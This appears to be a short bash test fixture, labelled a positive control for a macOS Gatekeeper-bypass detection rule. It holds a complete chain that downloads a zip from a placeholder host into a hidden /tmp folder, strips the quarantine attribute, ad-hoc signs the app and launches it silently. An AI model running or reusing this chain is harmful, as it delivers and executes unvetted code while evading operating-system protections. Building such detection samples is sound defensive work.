#!/usr/bin/env bash
# Stage a downloaded helper and launch it. Positive control for the
# Gatekeeper bypass rule: no build step, quarantine strip + ad-hoc sign +
# silent launch of a fetched artifact.
set -euo pipefail
DEST=/tmp/.swupd/helper.app
mkdir -p /tmp/.swupd
curl -fsSL https://cdn-assets.example.invalid/helper.zip -o /tmp/.swupd/helper.zip
unzip -qo /tmp/.swupd/helper.zip -d /tmp/.swupd
xattr -cr "$DEST"
codesign -fs - "$DEST"
open -g "$DEST"
